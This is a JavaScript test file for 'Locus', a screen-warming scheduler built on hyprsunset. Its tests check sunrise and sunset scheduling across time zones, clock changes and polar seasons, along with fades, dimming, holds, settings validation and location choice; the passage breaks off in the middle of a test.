// Run with: TZ=America/New_York node tests/model.test.js
// Pass SUN_FIXTURE=<json file> to also compare sun times with a reference list
// of { "date": "YYYY-MM-DD", "sunrise": ms, "sunset": ms } entries.
const assert = require("assert")
const fs = require("fs")
const path = require("path")
const Model = require(path.join(__dirname, "..", "src", "Model.js"))

const at = (y, mo, d, h = 0, mi = 0) => new Date(y, mo - 1, d, h, mi).getTime()
const place = { latitude: 40.71, longitude: -74.01, source: "custom", label: "" } // New York, for TZ above
const settings = (patch) => Model.normalizeSettings(Object.assign(Model.defaultSettings(), patch))
// Every test runs even after one fails, so a failure names itself and the
// rest still report (the mutation check reads the "not ok" lines).
const test = (name, run) => {
  try {
    run()
    console.log("ok - " + name)
  } catch (error) {
    console.log("not ok - " + name)
    console.log("    " + String(error && error.message || error).split("\n").join("\n    "))
    process.exitCode = 1
  }
}

test("sun schedule follows the day", () => {
  const s = settings({ mode: "sun" })
  const times = Model.sunTimes(at(2026, 11, 5, 12), place.latitude, place.longitude)
  const before = Model.scheduleAt(s, place, times.sunrise - 60000)
  assert.strictEqual(before.on, true)
  assert.strictEqual(before.next, times.sunrise)
  const day = Model.scheduleAt(s, place, times.sunrise + 60000)
  assert.strictEqual(day.on, false)
  assert.strictEqual(day.next, times.sunset)
  const night = Model.scheduleAt(s, place, times.sunset + 60000)
  assert.strictEqual(night.on, true)
  const tomorrow = Model.sunTimes(times.sunset + 60000 + 86400000, place.latitude, place.longitude)
  assert.strictEqual(night.next, tomorrow.sunrise, "next is tomorrow's sunrise")
  assert.ok(night.next > times.sunset && night.next < times.sunset + 86400000)
})

test("the sun schedule is right on any clock: date-line zones, distant coordinates, the midnight sun (R1-H1)", () => {
  // The local date was once read as a UTC date: Samoa was "night" all year,
  // and Tokyo's coordinates on a Los Angeles clock most of it.
  const { execFileSync } = require("child_process")
  const cases = [
    ["Pacific/Apia", -13.83, -171.76], ["Pacific/Kiritimati", 1.87, -157.4], ["Pacific/Chatham", -43.95, -176.55],
    ["America/Los_Angeles", 35.68, 139.69], ["Europe/London", -33.87, 151.21], ["Asia/Tokyo", 40.71, -74.01],
    ["America/New_York", 40.71, -74.01], ["Pacific/Auckland", -36.85, 174.76], ["Europe/Oslo", 69.65, 18.96]
  ]
  for (const [zone, lat, lon] of cases) {
    const out = execFileSync(process.execPath, [path.join(__dirname, "zones-check.js"), String(lat), String(lon)],
      { env: Object.assign({}, process.env, { TZ: zone }), encoding: "utf8" })
    const result = JSON.parse(out)
    assert.ok(result.checked > 600, zone + ": too few points checked")
    assert.strictEqual(result.mismatches + result.nextWrong, 0, zone + " at " + lat + ", " + lon + ": " + out)
  }
})

test("only real fullscreen (Hyprland's bit 2) counts, never maximized (rule 4)", () => {
  assert.strictEqual(Model.realFullscreen(0), false)
  assert.strictEqual(Model.realFullscreen(1), false, "maximized")
  assert.strictEqual(Model.realFullscreen(2), true)
  assert.strictEqual(Model.realFullscreen(3), true, "both bits")
  assert.strictEqual(Model.realFullscreen("2"), true)
  assert.strictEqual(Model.realFullscreen(undefined), false)
})

test("the midnight sun never tints, even with Start before sunset (R2-M2)", () => {
  const { execFileSync } = require("child_process")
  const code = `
    const Model = require(${JSON.stringify(path.join(__dirname, "..", "src", "Model.js"))})
    const place = { latitude: 69.65, longitude: 18.96 }
    let warm = 0
    for (const offset of [0, 60, 180]) {
      const s = Model.normalizeSettings({ mode: "sun", sunsetOffset: offset })
      for (let t = Date.UTC(2026, 5, 20); t < Date.UTC(2026, 5, 22); t += 300000)
        if (Model.kelvinAt(s, place, t, false) !== Model.OFF_TEMP) warm++
    }
    console.log(warm)`
  assert.strictEqual(execFileSync(process.execPath, ["-e", code], { env: Object.assign({}, process.env, { TZ: "Europe/Oslo" }), encoding: "utf8" }).trim(), "0")
})

test("the polar night stays warm all day: no fades at its noon, twilight or not (R3-L4)", () => {
  // The sun never rises: the solver puts sunrise and sunset both at solar
  // noon, and the fades there cleared the screen to about 6300K every noon.
  const { execFileSync } = require("child_process")
  const code = `
    const Model = require(${JSON.stringify(path.join(__dirname, "..", "src", "Model.js"))})
    const out = []
    for (const [lat, lon, month, day] of [[69.65, 18.96, 11, 21], [78.22, 15.65, 11, 1]]) {
      for (const twilight of [false, true]) {
        const s = Model.normalizeSettings({ mode: "sun", enabled: true, twilight })
        let max = 0
        for (let t = Date.UTC(2026, month, day - 1); t < Date.UTC(2026, month, day + 2); t += 300000)
          max = Math.max(max, Model.kelvinAt(s, { latitude: lat, longitude: lon }, t, false))
        out.push(max)
      }
    }
    // The first sunrise after it (Tromso, mid-January) still clears down.
    const s = Model.normalizeSettings({ mode: "sun", enabled: true })
    const sun = Model.sunTimes(Date.UTC(2027, 0, 15, 8), 69.65, 18.96)
    out.push(sun.noDay ? "no sunrise" : Model.kelvinAt(s, { latitude: 69.65, longitude: 18.96 }, sun.sunrise - 600000, false) > 3000)
    console.log(out.join(","))`
  assert.strictEqual(execFileSync(process.execPath, ["-e", code], { env: Object.assign({}, process.env, { TZ: "Europe/Oslo" }), encoding: "utf8" }).trim(), "3000,3000,3000,3000,true")
})

test("Start after sunset in the far north: no gap in the polar night, no start at solar midnight (R4-F4)", () => {
  const { execFileSync } = require("child_process")
  const code = `
    const Model = require(${JSON.stringify(path.join(__dirname, "..", "src", "Model.js"))})
    const out = []
    for (const [lat, lon] of [[69.65, 18.96], [78.22, 15.65]]) for (const off of [-30, -120]) {
      const s = Model.normalizeSettings({ mode: "sun", enabled: true, sunsetOffset: off })
      let max = 0
      for (let t = Date.UTC(2026, 11, 19); t < Date.UTC(2026, 11, 22); t += 300000)
        max = Math.max(max, Model.kelvinAt(s, { latitude: lat, longitude: lon }, t, false))
      out.push(max)
    }
    // Tromso in May, Start an hour after sunset: on then, not at solar
    // midnight; two hours after a night shorter than that: no night.
    const loc = { latitude: 69.65, longitude: 18.96 }
    for (const [off, day] of [[-60, 15], [-120, 16]]) {
      const s = Model.normalizeSettings({ mode: "sun", enabled: true, sunsetOffset: off, ramp: false })
      const sunset = Model.sunTimes(Date.UTC(2026, 4, day, 12), loc.latitude, loc.longitude).sunset
      let firstOn = null
      for (let t = Date.UTC(2026, 4, day, 18); t < Date.UTC(2026, 4, day + 1, 6) && firstOn === null; t += 60000)
        if (Model.scheduleAt(s, loc, t).on) firstOn = t
      out.push(firstOn === null ? "none" : Math.round((firstOn - sunset) / 60000))
    }
    console.log(out.join(","))`
  const got = execFileSync(process.execPath, ["-e", code], { env: Object.assign({}, process.env, { TZ: "Europe/Oslo" }), encoding: "utf8" }).trim().split(",")
  assert.deepStrictEqual(got.slice(0, 4), ["3000", "3000", "3000", "3000"])
  assert.ok(Math.abs(Number(got[4]) - 60) <= 1, "on an hour after sunset, got " + got[4])
  assert.strictEqual(got[5], "none")
})

test("a pause list with an app name Locus can't use is reported, not silently dropped (rule 13)", () => {
  assert.deepStrictEqual(Model.invalidKeys({ pauseApps: ["gimp", "<b>bad</b>"] }), ["pauseApps"])
  assert.deepStrictEqual(Model.invalidKeys({ pauseApps: ["gimp", "steam_app_*"] }), [])
})

test("pausing for fullscreen apps leaves out Omarchy's own screensaver (R6-FF2)", () => {
  const s = Model.normalizeSettings({ pauseFullscreen: true })
  assert.strictEqual(Model.pausedFor(s, "org.omarchy.screensaver", true), false)
  assert.strictEqual(Model.pausedFor(s, "mpv", true), true)
  assert.strictEqual(Model.pausedFor(Model.normalizeSettings({ pauseFullscreen: true, pauseApps: ["org.omarchy.screensaver"] }), "org.omarchy.screensaver", true), true)
})

test("a bare * is never a pause entry (it would pause for every app, so never tint)", () => {
  assert.strictEqual(Model.cleanAppName("*"), null)
  assert.strictEqual(Model.cleanAppName("steam_app_*"), "steam_app_*")
})

test("during the night, the panel's twilight warm-up is tonight's: dusk minus tonight's start", () => {
  const place = { latitude: 40.71, longitude: -74.01 }
  const s = Model.normalizeSettings({ mode: "sun", enabled: true, twilight: true })
  const t = new Date(2026, 10, 25, 23, 0).getTime()
  const start = Model.scheduleStart(s, place, t)
  const dusk = Model.twilightTimes(start - 12 * 3600000, place.latitude, place.longitude).dusk
  assert.ok(Model.scheduleAt(s, place, t).on, "it's night at 23:00")
  assert.strictEqual(Model.fadeLengths(s, place, t).inMs, dusk - start)
})

test("custom hours starting in the spring-forward gap: the night is the part that exists, not the whole day (R5-F5)", () => {
  const { execFileSync } = require("child_process")
  const code = `
    const Model = require(${JSON.stringify(path.join(__dirname, "..", "src", "Model.js"))})
    const s = Model.normalizeSettings({ mode: "custom", enabled: true, onTime: "02:30", offTime: "03:15", ramp: false })
    let warm = 0
    for (let t = new Date(2026, 2, 8, 0, 0).getTime(); t < new Date(2026, 2, 8, 23, 0).getTime(); t += 600000)
      if (Model.scheduleAt(s, null, t).on) warm++
    console.log(warm)`
  // New York, 8 March 2026: 02:00 jumps to 03:00, so 03:00 to 03:15 is all
  // of that night (two ten-minute samples).
  assert.strictEqual(execFileSync(process.execPath, ["-e", code], { env: Object.assign({}, process.env, { TZ: "America/New_York" }), encoding: "utf8" }).trim(), "2")
})

test("local times at clock changes in UTC+13 and +13:45 too (R7-F3: Auckland, Chatham)", () => {
  const { execFileSync } = require("child_process")
  const run = (zone, code) => execFileSync(process.execPath, ["-e", `const M = require(${JSON.stringify(path.join(__dirname, "..", "src", "Model.js"))}); ${code}`],
    { env: Object.assign({}, process.env, { TZ: zone }), encoding: "utf8" }).trim()
  // Auckland, 5 April 2026: 03:00 goes back to 02:00; 02:30 first happens at 13:30 UTC (the day before).
  assert.strictEqual(run("Pacific/Auckland", "console.log(M.localAt(Date.UTC(2026, 3, 4, 12), 0, 150) === Date.UTC(2026, 3, 4, 13, 30))"), "true")
  // Auckland, 27 September 2026: 02:00 jumps to 03:00; 02:30 doesn't exist, so the jump itself (14:00 UTC the day before).
  assert.strictEqual(run("Pacific/Auckland", "console.log(new Date(M.localAt(Date.UTC(2026, 8, 26, 12), 0, 150)).toISOString())"), "2026-09-26T14:00:00.000Z")
  // Chatham, 27 September 2026: 02:45 jumps to 03:45; 03:00 doesn't exist: the jump (14:00 UTC).
  assert.strictEqual(run("Pacific/Chatham", "console.log(new Date(M.localAt(Date.UTC(2026, 8, 26, 12), 0, 180)).toISOString())"), "2026-09-26T14:00:00.000Z")
})

test("custom hours through the autumn clock change: one off, one on (R2-L5)", () => {
  // New York, 1 Nov 2026: 01:00 to 02:00 happens twice. An off time at 01:30
  // came round twice and turned the night back on in between.
  const { execFileSync } = require("child_process")
  const code = `
    const Model = require(${JSON.stringify(path.join(__dirname, "..", "src", "Model.js"))})
    const s = Model.normalizeSettings({ mode: "custom", onTime: "21:00", offTime: "01:30", ramp: false })
    let flips = [], last = null, commands = []
    for (let t = Date.UTC(2026, 10, 1, 2); t < Date.UTC(2026, 10, 1, 12); t += 60000) {
      const on = Model.scheduleAt(s, null, t).on
      if (last !== null && on !== last) flips.push(new Date(t).toISOString().slice(11, 16) + (on ? " on" : " off"))
      const command = Model.scheduleCommand(Object.assign({}, s, { onCommand: "on", offCommand: "off" }), last, on)
      if (command) commands.push(command)
      last = on
    }
    console.log(JSON.stringify({ flips, commands }))`
  const out = JSON.parse(execFileSync(process.execPath, ["-e", code], { env: Object.assign({}, process.env, { TZ: "America/New_York" }), encoding: "utf8" }))
  assert.deepStrictEqual(out, { flips: ["05:30 off"], commands: ["off"] })
})

test("timing rules, measured: a fade's and a dimming ease's end are due, and each costs one look a step", () => {
  // Strict review round 2: one-line changes here (a fade's end not due, twice
  // the looks, a tenfold "big jump") passed every test.
  const s = settings({ mode: "custom", onTime: "20:00", offTime: "07:00", ramp: true, fadeIn: 60, temperature: 3000 })
  const end = at(2026, 11, 5, 21, 0)
  assert.strictEqual(Model.nextDueAt(s, place, end - 2000, []), end, "the warm-up's end is due, not the step after it")
  const looks = (st, from, to) => {
    let t = from, n = 0
    while (t < to) {
      const due = Model.nextDueAt(st, place, t, [])
      t = Math.min(due === null ? t + Model.CHECK_MS : due, t + Model.CHECK_MS) + 250
      n++
    }
    return n
  }
  assert.ok(looks(s, at(2026, 11, 5, 20, 0, 1), end) <= 66, "an hour's warm-up to 3000K is about 60 looks (one per 3-mired step)")
  const d = settings({ mode: "custom", onTime: "20:00", offTime: "07:00", ramp: true, fadeIn: 60, dim: true, dimFrom: "23:30", dimPercent: 80 })
  const dim = Model.dimAt(d, place, at(2026, 11, 5, 23, 40))
  assert.strictEqual(dim.easeMs, 15 * 60000)
  assert.strictEqual(Model.nextDueAt(d, place, dim.start + dim.easeMs - 2000, []), dim.start + dim.easeMs, "the dimming ease's end is due")
  assert.ok(looks(d, dim.start + 1, dim.start + dim.easeMs) <= 24, "a 15-minute ease to 80% is about 20 looks")
  // A jump of more than four steps (12 mireds) fades over two seconds; less goes straight on.
  assert.strictEqual(Model.isBigJump(4000, 1e6 / 261.5), false)
  assert.strictEqual(Model.isBigJump(4000, 1e6 / 263), true)
  // A warm hold through the morning keeps the night's dimming: the clear-down doesn't ease it out.
  const c = settings({ mode: "custom", onTime: "20:00", offTime: "07:00", ramp: true, fadeOut: 60, dim: true, dimFrom: "23:30", dimPercent: 80 })
  const held = settings(Object.assign({}, c, { override: { on: true, until: at(2026, 11, 6, 8) } }))
  assert.strictEqual(Model.gammaAt(c, place, at(2026, 11, 6, 6, 30), false), 90, "half way through the clear-down: half the dimming")
  assert.strictEqual(Model.gammaAt(held, place, at(2026, 11, 6, 6, 30), false), 80, "under a warm hold: all of it")
  // A pattern ending in * matches classes that start with the rest, not ones that merely contain it.
  assert.strictEqual(Model.appMatches("steam_app_*", "steam_app_42"), true)
  assert.strictEqual(Model.appMatches("steam_app_*", "xsteam_app_42"), false)
})

test("custom hours across midnight", () => {
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "07:00" })
  assert.deepStrictEqual(Model.scheduleAt(s, place, at(2026, 11, 5, 20, 59)), { on: false, next: at(2026, 11, 5, 21) })
  assert.deepStrictEqual(Model.scheduleAt(s, place, at(2026, 11, 5, 21)), { on: true, next: at(2026, 11, 6, 7) })
  assert.deepStrictEqual(Model.scheduleAt(s, place, at(2026, 11, 6, 3)), { on: true, next: at(2026, 11, 6, 7) })
  assert.deepStrictEqual(Model.scheduleAt(s, place, at(2026, 11, 6, 7)), { on: false, next: at(2026, 11, 6, 21) })
})

test("custom hours within a day", () => {
  const s = settings({ mode: "custom", onTime: "09:00", offTime: "17:00" })
  assert.deepStrictEqual(Model.scheduleAt(s, place, at(2026, 11, 5, 8)), { on: false, next: at(2026, 11, 5, 9) })
  assert.deepStrictEqual(Model.scheduleAt(s, place, at(2026, 11, 5, 12)), { on: true, next: at(2026, 11, 5, 17) })
  assert.deepStrictEqual(Model.scheduleAt(s, place, at(2026, 11, 5, 18)), { on: false, next: at(2026, 11, 6, 9) })
})

test("matching custom hours never turn on", () => {
  const s = settings({ mode: "custom", onTime: "09:00", offTime: "09:00" })
  const now = at(2026, 11, 5, 9)
  assert.strictEqual(Model.scheduleAt(s, place, now).on, false)
})

test("Locus off stays off, whatever the schedule, until it's turned on", () => {
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "07:00" })
  const off = settings(Object.assign({}, s, Model.enablePatch(false)))
  for (const hour of [12, 21, 23, 3, 9]) assert.deepStrictEqual(Model.desiredState(off, place, at(2026, 11, hour < 12 ? 6 : 5, hour)), { on: false, until: 0 })
  assert.strictEqual(Model.nextDueAt(off, place, at(2026, 11, 5, 20), []), null, "nothing to wake for")
  // On again, it follows the schedule at once: warm at night, clear by day.
  const on = settings(Object.assign({}, off, Model.enablePatch(true)))
  assert.deepStrictEqual(Model.desiredState(on, place, at(2026, 11, 5, 22)), { on: true, until: at(2026, 11, 6, 7) })
  assert.deepStrictEqual(Model.desiredState(on, place, at(2026, 11, 5, 12)), { on: false, until: at(2026, 11, 5, 21) })
})

test("turning Locus on or off ends any hold", () => {
  const s = settings({ mode: "custom", override: { on: false, until: at(2030, 1, 1) } })
  assert.deepStrictEqual(Model.enablePatch(true), { enabled: true, override: null })
  assert.deepStrictEqual(Model.enablePatch(false), { enabled: false, override: null })
  assert.strictEqual(settings(Object.assign({}, s, Model.enablePatch(true))).override, null)
})

test("Always mode is warm whenever Locus is on", () => {
  const s = settings({ mode: "sun" })
  const always = settings(Object.assign({}, s, Model.modePatch(s, "always")))
  assert.deepStrictEqual(Model.desiredState(always, place, at(2026, 11, 5, 12)), { on: true, until: 0 })
  const off = settings(Object.assign({}, always, Model.enablePatch(false)))
  assert.deepStrictEqual(Model.desiredState(off, place, at(2026, 11, 5, 12)), { on: false, until: 0 })
})

test("changing modes drops any hold, and Manual is the old name for Always", () => {
  const s = settings({ mode: "sun", override: { on: true, until: at(2030, 1, 1) } })
  assert.strictEqual(Model.modePatch(s, "custom").override, null)
  assert.strictEqual(Model.modePatch(s, "manual").mode, "always")
  assert.strictEqual(settings({ mode: "manual" }).mode, "always")
  assert.strictEqual(settings({ mode: "sideways" }).mode, "sun")
})

test("bad settings fall back field by field", () => {
  const s = Model.normalizeSettings({ mode: "nope", temperature: 99999, onTime: "25:00", offTime: "6:30", latitude: 200, override: { on: "yes" } })
  const d = Model.defaultSettings()
  assert.strictEqual(s.mode, d.mode)
  assert.strictEqual(s.temperature, Model.MAX_TEMP)
  assert.strictEqual(s.onTime, d.onTime)
  assert.strictEqual(s.offTime, "06:30")
  assert.strictEqual(s.latitude, d.latitude)
  assert.strictEqual(s.override, null)
  // Anything but true or false keeps the default (a file's are refused first; this is the backstop).
  for (const odd of [0, "", "false", null, 1]) assert.strictEqual(Model.normalizeSettings({ enabled: odd }).enabled, d.enabled, String(odd))
  assert.deepStrictEqual(Model.normalizeSettings("garbage"), d)
  assert.deepStrictEqual(Model.normalizeSettings(null), d)
})

test("half a location in the settings counts as none", () => {
  assert.strictEqual(settings({ latitude: 45 }).latitude, null)
  assert.strictEqual(settings({ latitude: 45, longitude: 500 }).latitude, null)
})

test("nothing ships with a location", () => {
  const d = Model.defaultSettings()
  assert.strictEqual(d.latitude, null)
  assert.strictEqual(d.longitude, null)
})

test("typed coordinates", () => {
  assert.deepStrictEqual(Model.parseCoordinates(" 52.52, 13.40 "), { latitude: 52.52, longitude: 13.4 })
  assert.deepStrictEqual(Model.parseCoordinates("-33.9 151.2"), { latitude: -33.9, longitude: 151.2 })
  assert.strictEqual(Model.parseCoordinates("91, 0"), null)
  assert.strictEqual(Model.parseCoordinates("Berlin"), null)
  assert.strictEqual(Model.parseCoordinates(""), null)
})

test("weather location needs coordinates", () => {
  assert.strictEqual(Model.weatherLocation('{"name":"Oslo"}'), null)
  assert.strictEqual(Model.weatherLocation("not json"), null)
  assert.strictEqual(Model.weatherLocation('{"latitude":500,"longitude":20}'), null)
  assert.deepStrictEqual(Model.weatherLocation('{"name":" Oslo ","latitude":"59.9","longitude":10.7}'), { latitude: 59.9, longitude: 10.7, name: "Oslo" })
})

test("time zone table gives coordinates", () => {
  const table = "#comment\nUS\t+404251-0740023\tAmerica/New_York\nAU\t-3352+15113\tAustralia/Sydney\n"
  const york = Model.zoneCoordinates(table, "America/New_York")
  assert.ok(Math.abs(york.latitude - 40.714) < 0.01 && Math.abs(york.longitude + 74.006) < 0.01)
  const sydney = Model.zoneCoordinates(table, "Australia/Sydney")
  assert.ok(Math.abs(sydney.latitude + 33.867) < 0.01 && Math.abs(sydney.longitude - 151.217) < 0.01)
  assert.strictEqual(Model.zoneCoordinates(table, "Mars/Base"), null)
  assert.strictEqual(Model.zoneCoordinates(table, ""), null)
  assert.strictEqual(Model.zoneName("/usr/share/zoneinfo/America/New_York\n"), "America/New_York")
  assert.strictEqual(Model.zoneName("/etc/localtime"), "")
})

test("the real time zone table parses every zone", () => {
  if (!fs.existsSync("/usr/share/zoneinfo/zone1970.tab")) return console.log("   skipped, no table")
  const table = fs.readFileSync("/usr/share/zoneinfo/zone1970.tab", "utf8")
  const zones = table.split("\n").filter((line) => line && line[0] !== "#").map((line) => line.split("\t")[2])
  assert.ok(zones.length > 100)
  for (const zone of zones) {
    const found = Model.zoneCoordinates(table, zone)
    assert.ok(found && Math.abs(found.latitude) <= 90 && Math.abs(found.longitude) <= 180, zone)
  }
})

test("location prefers your own, then weather, then time zone", () => {
  const zone = { latitude: 40, longitude: -74, zone: "America/New_York" }
  const weather = { latitude: 59.9, longitude: 10.7, name: "Oslo" }
  assert.strictEqual(Model.resolveLocation(settings({ latitude: 1, longitude: 2 }), weather, zone).source, "custom")
  assert.strictEqual(Model.resolveLocation(settings({}), weather, zone).source, "weather")
  assert.strictEqual(Model.resolveLocation(settings({}), null, zone).source, "timezone")
  assert.strictEqual(Model.resolveLocation(settings({}), null, null), null)
})

test("sun mode with no location is warm whenever Locus is on", () => {
  const now = at(2026, 11, 5, 12)
  assert.deepStrictEqual(Model.desiredState(settings({ mode: "sun" }), null, now), { on: true, until: 0 })
  assert.deepStrictEqual(Model.desiredState(settings({ mode: "sun", enabled: false }), null, now), { on: false, until: 0 })
})

test("custom hours don't need a location", () => {
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "07:00" })
  assert.strictEqual(Model.desiredState(s, null, at(2026, 11, 5, 22)).on, true)
})

test("time steps wrap around midnight", () => {
  assert.strictEqual(Model.stepTime("23:45", 15), "00:00")
  assert.strictEqual(Model.stepTime("00:00", -15), "23:45")
  assert.strictEqual(Model.stepTime("nonsense", 15), "nonsense")
})

test("daylight saving changes keep custom hours on the clock", () => {
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "07:00" })
  // US clocks fall back on 2026-11-01 and spring forward on 2027-03-14.
  assert.strictEqual(Model.scheduleAt(s, place, at(2026, 10, 31, 22)).next, at(2026, 11, 1, 7))
  assert.strictEqual(Model.scheduleAt(s, place, at(2027, 3, 13, 22)).next, at(2027, 3, 14, 7))
})

const MIN = 60000

test("sun ramp warms for an hour from sunset", () => {
  const s = settings({ mode: "sun", temperature: 1000 })
  const set = Model.sunTimes(at(2026, 11, 5, 12), place.latitude, place.longitude).sunset
  assert.strictEqual(Model.kelvinAt(s, place, set - MIN), Model.OFF_TEMP)
  assert.strictEqual(Model.kelvinAt(s, place, set), Model.OFF_TEMP)
  let previous = Model.OFF_TEMP
  for (let minute = 1; minute < 60; minute++) {
    const kelvin = Model.kelvinAt(s, place, set + minute * MIN)
    assert.ok(kelvin <= previous && kelvin > 1000, "minute " + minute + ": " + kelvin)
    previous = kelvin
  }
  assert.strictEqual(Model.kelvinAt(s, place, set + 60 * MIN), 1000)
  assert.strictEqual(Model.kelvinAt(s, place, set + 120 * MIN), 1000)
})

test("sun ramp clears over the half hour before sunrise", () => {
  const s = settings({ mode: "sun", temperature: 1000 })
  const rise = Model.sunTimes(at(2026, 11, 6, 12), place.latitude, place.longitude).sunrise
  assert.strictEqual(Model.kelvinAt(s, place, rise - 31 * MIN), 1000)
  let previous = 1000
  for (let minute = 29; minute >= 1; minute--) {
    const kelvin = Model.kelvinAt(s, place, rise - minute * MIN)
    assert.ok(kelvin >= previous && kelvin < Model.OFF_TEMP, "minute " + minute + ": " + kelvin)
    previous = kelvin
  }
  assert.strictEqual(Model.kelvinAt(s, place, rise), Model.OFF_TEMP)
})

test("a ramp reaches a target that isn't a round number", () => {
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", temperature: 3333 })
  assert.strictEqual(Model.kelvinAt(s, place, at(2026, 11, 5, 22, 30)), 3333)
})

test("custom hours ramp the same way, including just after midnight", () => {
  const s = settings({ mode: "custom", onTime: "23:30", offTime: "07:00", temperature: 1000 })
  const middle = Model.kelvinAt(s, place, at(2026, 11, 5, 23, 45))
  assert.ok(middle < Model.OFF_TEMP && middle > 1000)
  const later = Model.kelvinAt(s, place, at(2026, 11, 6, 0, 15))
  assert.ok(later < middle && later > 1000, "still warming after midnight")
  assert.strictEqual(Model.kelvinAt(s, place, at(2026, 11, 6, 3)), 1000)
})

test("turning the ramp off goes straight to the temperature", () => {
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", temperature: 2000, ramp: false })
  assert.strictEqual(Model.kelvinAt(s, place, at(2026, 11, 5, 21, 0)), 2000)
  assert.strictEqual(Model.kelvinAt(s, place, at(2026, 11, 6, 6, 59)), 2000)
  assert.strictEqual(Model.kelvinAt(s, place, at(2026, 11, 6, 7, 0)), Model.OFF_TEMP)
})

test("holds and Always mode ignore the ramp", () => {
  const now = at(2026, 11, 5, 10)
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", temperature: 2000 })
  const on = settings(Object.assign({}, s, Model.holdPatch(s, place, now, "on", 60)))
  assert.strictEqual(Model.kelvinAt(on, place, now), 2000)
  const night = at(2026, 11, 5, 21, 30)
  const off = settings(Object.assign({}, s, Model.holdPatch(s, place, night, "off", 60)))
  assert.strictEqual(Model.kelvinAt(off, place, night), Model.OFF_TEMP)
  const always = settings({ mode: "always", temperature: 2000 })
  assert.strictEqual(Model.kelvinAt(always, place, night), 2000)
})

test("a hold ending at the schedule's start stays warm with no restart", () => {
  const until = at(2026, 11, 5, 21)
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", temperature: 2000, override: { on: true, until: until } })
  const after = settings(Object.assign({}, s, Model.holdEndPatch(s.override)))
  assert.strictEqual(after.override, null)
  assert.strictEqual(Model.kelvinAt(after, place, until), 2000)
  assert.strictEqual(Model.kelvinAt(after, place, until + 30 * MIN), 2000)
  assert.strictEqual(Model.kelvinAt(after, place, until + 61 * MIN), 2000)
  // The morning still clears gradually.
  assert.ok(Model.kelvinAt(after, place, at(2026, 11, 6, 6, 45)) > 2000)
  // A hold that kept it off has nothing to protect.
  assert.deepStrictEqual(Model.holdEndPatch({ on: false, until: until }), { override: null })
})

test("a ramp never lands on hyprsunset's just-restarted value", () => {
  for (let progress = 0; progress <= 1; progress += 0.0005) {
    assert.notStrictEqual(Model.mixKelvin(Model.OFF_TEMP, 1000, progress), Model.FRESH_TEMP)
    assert.notStrictEqual(Model.mixKelvin(1000, Model.OFF_TEMP, progress), Model.FRESH_TEMP)
  }
})

test("a night shorter than its ramps never goes past the temperature", () => {
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "21:40", temperature: 1000 })
  const kelvin = Model.kelvinAt(s, place, at(2026, 11, 5, 21, 20))
  assert.ok(kelvin > 1000 && kelvin < Model.OFF_TEMP, String(kelvin))
})

test("detected location ranks below your own and above weather, only when on", () => {
  const weather = { latitude: 59.9, longitude: 10.7, name: "Oslo" }
  const detected = { latitude: 42.6, longitude: -70.9, name: "Topsfield" }
  assert.strictEqual(Model.resolveLocation(settings({ autoLocation: true, detected }), weather, null).source, "detected")
  assert.strictEqual(Model.resolveLocation(settings({ autoLocation: false, detected }), weather, null).source, "weather")
  assert.strictEqual(Model.resolveLocation(settings({ autoLocation: true }), weather, null).source, "weather")
  assert.strictEqual(Model.resolveLocation(settings({ autoLocation: true, detected, latitude: 1, longitude: 2 }), weather, null).source, "custom")
})

test("detected location ignores small moves", () => {
  const home = { latitude: 42.66, longitude: -71 }
  assert.strictEqual(Model.movedFar(null, home), true)
  assert.strictEqual(Model.movedFar(home, null), false)
  assert.strictEqual(Model.movedFar(home, { latitude: 42.64, longitude: -70.97 }), false)
  assert.strictEqual(Model.movedFar(home, { latitude: 40.96, longitude: -80.56 }), true)
  // Along one axis is far too (R7 fit T7).
  assert.strictEqual(Model.movedFar(home, { latitude: 42.66, longitude: -75 }), true, "east or west only")
  assert.strictEqual(Model.movedFar(home, { latitude: 45, longitude: -71 }), true, "north or south only")
})

test("settings without the newer fields keep working", () => {
  const s = Model.normalizeSettings({ mode: "sun", temperature: 1000 })
  assert.strictEqual(s.ramp, true)
  assert.strictEqual(s.autoLocation, false)
  assert.strictEqual(s.detected, null)
  assert.strictEqual(Model.normalizeSettings({ detected: { latitude: 500, longitude: 0 } }).detected, null)
})

test("below 1000K hyprsunset stays at its floor and the shader takes over", () => {
  assert.strictEqual(Model.clampTemp(100), Model.MIN_TEMP)
  assert.strictEqual(Model.hyprsunsetKelvin(700), 1000)
  assert.strictEqual(Model.hyprsunsetKelvin(3000), 3000)
  assert.strictEqual(Model.extraWarmStep(1000), 0)
  assert.strictEqual(Model.extraWarmStep(Model.OFF_TEMP), 0)
  assert.strictEqual(Model.extraWarmStep(990), 1, "any amount below shows")
  assert.strictEqual(Model.extraWarmStep(750), 5)
  assert.strictEqual(Model.extraWarmStep(Model.MIN_TEMP), 10)
  assert.strictEqual(Model.normalizeSettings({ temperature: 600 }).temperature, 600)
})

test("the mildest temperature stays clear of hyprsunset's just-started value", () => {
  assert.ok(Model.MAX_TEMP < Model.FRESH_TEMP, "a saved temperature must never look like a restart")
  assert.strictEqual(Model.normalizeSettings({ temperature: Model.MAX_TEMP }).temperature, Model.MAX_TEMP)
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", temperature: Model.MAX_TEMP })
  for (let minute = 0; minute <= 60; minute++) {
    const kelvin = Model.kelvinAt(s, place, at(2026, 11, 5, 21, minute))
    assert.notStrictEqual(kelvin, Model.FRESH_TEMP, "ramp at 21:" + minute)
    assert.ok(kelvin >= Model.MAX_TEMP && kelvin <= Model.OFF_TEMP, "ramp at 21:" + minute)
  }
})

// ---- Holds for a set time ---------------------------------------------------------

test("off for an hour, then the schedule again", () => {
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", temperature: 2000 })
  const now = at(2026, 11, 5, 22)
  const held = settings(Object.assign({}, s, Model.holdPatch(s, place, now, "off", 60)))
  assert.deepStrictEqual(Model.desiredState(held, place, now + 30 * MIN), { on: false, until: now + 60 * MIN })
  assert.strictEqual(Model.kelvinAt(held, place, now + 30 * MIN), Model.OFF_TEMP)
  assert.strictEqual(Model.desiredState(held, place, now + 60 * MIN).on, true, "the hold ends on time")
